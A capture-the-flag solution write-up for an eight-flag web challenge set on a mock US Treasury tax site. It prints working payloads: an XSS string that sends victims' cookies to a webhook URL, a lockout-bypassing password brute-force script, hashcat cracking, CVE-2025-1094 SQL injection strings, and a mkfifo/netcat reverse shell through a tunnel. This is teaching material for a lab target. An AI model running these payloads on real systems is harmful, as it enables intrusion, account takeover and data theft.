# Solution file

## Introduction
This is an 8-flag challenge which tests you on a variety of web techniques (and some other).
1. Flag 1: Username acquisition (made-up technique but it's the best way I can describe it)
2. Flag 2: XSS
3. Flag 3: Business Logic
4. Flag 4: Business Logic, Authorization
5. Flag 5: Fuzzing
6. Flag 6: Hash Cracking
7. Flag 7: CVE, SQLi
8. Flag 8: CVE, SQL post-exploitation, Credential reuse


## Flags
### Flag 1
Download the PDF file available on `/about`. Run `exiftool treasury_overview.pdf` on it to acquire information about the file's metadata. Here you get Flag 1: `U53rn4m3_D15cl05ur3_V14_PDF_M3t4d4t4`, which is also a hint that the Author `benjamin.hudson@treasury.us.gov` should be taken note of.

### Flag 2
Upon visiting any of the three news articles, you will notice a view counter at the top. Looking at the requests, there's a `POST /api/tracking` which increments the view counter and a `GET /api/tracking?endpoint=*file*` which gets the view counter. This was implemented to allow players to realize that there's another user on the app which periodically visits the articles. The article views will increment over time.<br><br>

There's also a `GET /api/vote?endpoint=*file*&last` which responds with `"value":"N/A"`. This purpose of this request remains cryptic, until you take a look at the HTML. There's a hidden voting functionality. To vote, you can remove `display: none;` from the `voteDiv` class in the CSS or just reconstruct the request manually from the JS `fetch()` code. Upvoting or downvoting the article, then refreshing the page, reveals that the `GET /api/vote` request now responds with some information about the last client that voted, for example their User Agent, and reflects this on the page (partially inside an HTML comment). We can try for an `alert(1)` XSS PoC by breaking out of the HTML comment. We inject the following in our UA in the `POST /api/vote` request: `--><img src=x onerror=alert(1)><!--`. The PoC works, there's no input sanitization whatsoever.<br><br>

To actually exploit our victim, let's see if we can steal any cookies they might have. We inject the following to steal the victim's cookies and send them to a server we own, in this example the server "I own" is a web resource called [https://webhook.site](https://webhook.site): `--><img src=x onerror=window.location='https://webhook.site/ea0d7226-1c05-4306-aa2c-bf5e5dee55e5?exfiltration='+document.cookie><!--`. After injection, we go to the page to simulate the victim and confirm that the exploit works; our reguest gets sent to the webhook. We then wait for the victim to visit the page, and get their cookies: `Flag_2=A_U53r4g3nt_I5_Al50_U53r_Input;%20auth_token=YzE3ZDQ3MDJjNjc2ZWMwNg==;%20lang=en-GB`.

### Flag 3
We finally have an auth token required for login (which we need to b64 decode before using). And two known usernames; one from challenge description and one from PDF metadata. But it's not as simple as bruteforcing passwords, as trying that gets our account locked out after three failed attempts. Seemingly, after providing a valid username and a valid auth token, we only get 3 tries to submit the correct password.<br><br>

But there's a business logic vulnerability. Remember that we have two valid usernames. It turns out that using the same auth token for a different username resets the lockout counter. As such, we are able to brute force the password for both users by trying three login attempts with user1, then three attempts with user2, and repeat. Here's a partial Turbo Intruder script for that (in the script I do one attempt for each username instead of three):
```python
    #Switch between 2 accounts login
    #-----------------------------------------------------------------------------------------------
    user1 = "benjamin.hudson%40treasury.us.gov"
    user2 = "jeevacation%40gmail.com"
    for line in open('/home/jonnen98cool/john_hacks/wordlists/login_credentials/top_100000_passwords.txt'):
        engine.queue(target.req, [user1, line.rstrip()])
        engine.queue(target.req, [user2, line.rstrip()])
    #-----------------------------------------------------------------------------------------------
```
And the associated POST body: `username=%s&password=%s&token=c17d4702c676ec06`.<br><br>

We quickly find the correct PW for `benjamin.hudson@treasury.us.gov` which is `1234567890` but this account is disabled and we can't log in with it. Eventually, we also find the correct PW for `jeevacation@gmail.com` which is `matrix1`. We can log in, click on the newly appeared "File taxes" in the navbar, and get flag 3: `Fl4w3d_Brut3f0rc3_Pr0t3ct10n_L0g1c`

### Flag 4
After filing a tax we get to view our tax at the following endpoint: `/taxes/7eb7c906398c2993ffd26c678d61c8c3/<ID>`. Notably, after filing another tax, the hexadecimal string remains the same but the ID is incremented by one. Trying to fuzz for IDs reveals that we get 403 for existing records we aren't allowed to view, 200 for records our user has previously filed, and 404 for nonexisting records. Trying to change the hex string gives a 404 with `User not found`. This must mean that the string is somehow tied to the user.<br><br>

The catch here is that the hex string is the MD5 of the username, as opposed to a randomly generated one. After having confirmed this by MD5:ing our username, we can start fuzzing for taxes filed by other users we know of. MD5(`benjamin.hudson@treasury.us.gov`) --> `1d2127f0442887edba2e40e82aa7be73`, and requesting any ID with this string does not give a `User not found` error, confirming the user exists. Eventually we find a tax record containing flag 4: `Pr0p3r_Int_Pr0t3ct10n_Pr3d1ct4bl3_Str1ng`.

### Flag 5
Fuzzing the app for files/routes might have been something you did earlier, and now it will pay off. You will know of paths like `/admin`, but hopefully you also fuzzed the `/api` endpoint, which reveals the path that becomes useful for this flag: `/api/recovery`. With no session, this gives a 302 but with a session, it gives flag 5: `Alw4y5_W0rth_Fuzz1ng_AP1_Endp01nt5`.

### Flag 6
The discovered `/api/recovery` path takes an integer ID as input like such: `/api/recovery/<ID>`. Supplying a valid ID we get a hash in the response. This turns out to be that user's hashed password, and we can verify that with our own ID. To find our user's ID, we can simply look at `id` field under the `User` object for one of our filed taxes. We know our user's PW is `matrix1` so hashing that PW with the appropriate hash function should give the same result as the endpoint returns. So we could determine the hash type with the help of various tools and then hash our password to see if it matches, or - because the password is so weak - we can enter the hash `a6c9d976140ccf54d2fc91a9c96e9ac40fe5400ca7c04d166fd443d5d99c6a62` into [https://crackstation.net/](https://crackstation.net/) which cracks the hash and reveals the hashtype to be sha256.<br><br>

With all this power at our disposal - being able to get the password hash of any user on the application - what should we do? First of all, we would need to crack the hashes. Then we would need a way to figure out what username that password belongs to. This is not trivial. Luckily for us, we can do at least one of those things.<br><br>

Remember the PDF metadata username disclosure of `benjamin.hudson@treasury.us.gov`? Did you take a look at the authors of the news articles? They were `Benjamin Hudson` and `Matthew Saunders`, both presumably employees at the treasury. Perhaps they share the same e-mail address format? Requesting `/taxes/da536d4d1cdb6b02e7fec42f31495d2a/1` which is `/taxes/MD5(matthew.saunders@treasury.us.gov)/1` reveals that that notion is correct - we don't get a 404. Fuzzing for filed taxes for that username we find a tax record and with that, their user ID is revealed. Additionally, we see that their role is `Administrator` which makes them a prime target for a hash cracking attempt.<br><br>

To crack the hash you can use `hashcat` with rockyou.txt + rules (e.g. Dive rule or One rule to rule them all). Example command: `hashcat -m 1400 -a 0 '48f03002f44fd76e57a7be57f6c04010168dadb9554b861ebc7bf325ce6fd607' rockyou.txt -r one_rule_to_rule_them_all.rule --potfile-disable`. Once cracked you can log in to the admin's account with `matthew.saunders@treasury.us.gov:samurai20$` and using the same auth token as previously. Going to `/admin` gives flag 6: `Enf0rc3_R35tr1ct10n5_Ev3n_On_H1dd3n_Endp01nt5`

### Flag 7
There are a couple of pointers to help get this flag. In the `/admin` panel, there's this HTML comment associated with a form: `<!-- Handling of this request is outsourced to an external company for security reasons -->`. When submitting the form, there are also these two response headers:<br>
```
X-Powered-By: psql (PostgreSQL) 17.2
X-Secured-By: BeyondTrust
```
<br>

Searching for PostgreSQL 17.2 vulnerabilities, we find that `psql` (Postgres' command line tool) is vulnerable to SQLi under the right circumstances due to incorrect handling of multibyte characters, this is CVE-2025-1094.<br><br>

Parameters `id`, `active`, `role` are strict with respect to accepted input but parameter `password` is not. This is our injection point. The injection exploit utilizes an invalid multibyte sequence e.g. `%c0%27`. A simple URL-encoded PoC is `PWNED%c0%27;+SELECT+pg_sleep(3);--+-`.<br><br>

There are numerous techniques you can use to get the flag, I'll show an error-based one:
1. Enumerate shcema: `PWNED%c0%27;+SELECT+CAST((SELECT+datname+FROM+pg_database+LIMIT+1+OFFSET+0)+AS+int)--+-` (iterate over `OFFSET`). We find `us_treasury_department` (not a necessary step)
2. Enumerate tables: `PWNED%c0%27;+SELECT+CAST((SELECT+table_name+FROM+information_schema.tables+LIMIT+1+OFFSET+0)+AS+int)--+-`. We find a table `flag`
3. Enumerate columns of `flag` table: `PWNED%c0%27;+SELECT+CAST((SELECT+column_name+FROM+information_schema.columns+WHERE+table_name=(CHR(102)||CHR(108)||CHR(97)||CHR(103))+LIMIT+1+OFFSET+0)+AS+int)--+-`. Note that `flag` is represented using a series of string concatenations and the `CHR()` function, as this doens't require the use of single quotes. We get `flag_column` as an interesting column.
4. Get flag: `PWNED%c0%27;+SELECT+CAST((SELECT+flag_column+FROM+flag+LIMIT+1+OFFSET+0)+AS+int)--+-`. This gives us: `Flag 7: 2_Byt35_W45_En0ugh_T0_Br34ch_Th3_US_Tr345ury`

### Flag 8
With the SQLi flag secured, what's left? `psql` which the SQL commands are piped into actually has functionality to run system commands. To do this, you use `\!`. A PoC is: `aaaa%c0';+\!+sleep+3;+#` (the `#` at the end comments out the remaining part of the shell command which in this case will be the remainder of the SQL query). Now it's just a matter of getting a reverse shell.<br><br>

To get a rev shell, you will need to open up (or "port forward") a port on your PC if your PC is on an internal network different to the target host, which most home computers are. An easy-to-use tunneling service is [https://pinggy.io/], which creates a "tunnel" to your localhost on a specified port. This is what we want - a host on the Internet which acts as a proxy for sending and receiving requests. To use pingy to create a tunnel which maps to your localhost on port 4545, run the following `ssh` command: `ssh -p 443 -R0:localhost:4545 qr+tcp@free.pinggy.io`. You will then receive the public host which maps to your localhost, e.g. `tcp://fouhk-31-209-43-249.a.free.pinggy.link:46053`. So any TCP requests from the Internet to `fouhk-31-209-43-249.a.free.pinggy.link` on port `46053` will be forwarded to your `localhost` on `4545`. Now we can start a listener on our localhost: `nc -lvp 4545`. Finally, let's try a classic reverse shell in the `password` parameter to make the server connect back to our listener: `PWNED%c0';+\!+rm+/tmp/f%3bmkfifo+/tmp/f%3bcat+/tmp/f|/bin/sh+-i+2>%261|nc+fouhk-31-209-43-249.a.free.pinggy.link+46053+>/tmp/f;+#`. It works, our listener picked up the call.<br><br>

We are authenticated as `postgres`, who can't do much. Looking at the users with `cat /etc/passwd`, we can see a nonstandard user `mattAdmin`. This looks like it might be the same user as in the webapp, as they were an admin namned "Matthew". And for the final flag, it's just a credential reuse vulnerability, as I think you have been through enough at this point. To get flag 8, you input `samurai20$` to `su mattAdmin`, then `cat /home/mattAdmin/flag.txt` which gives you: `Flag 8: Tr345ury_C0mpr0m153d`. Congratulations on beating the entire challenge! I hope you enjoyed.
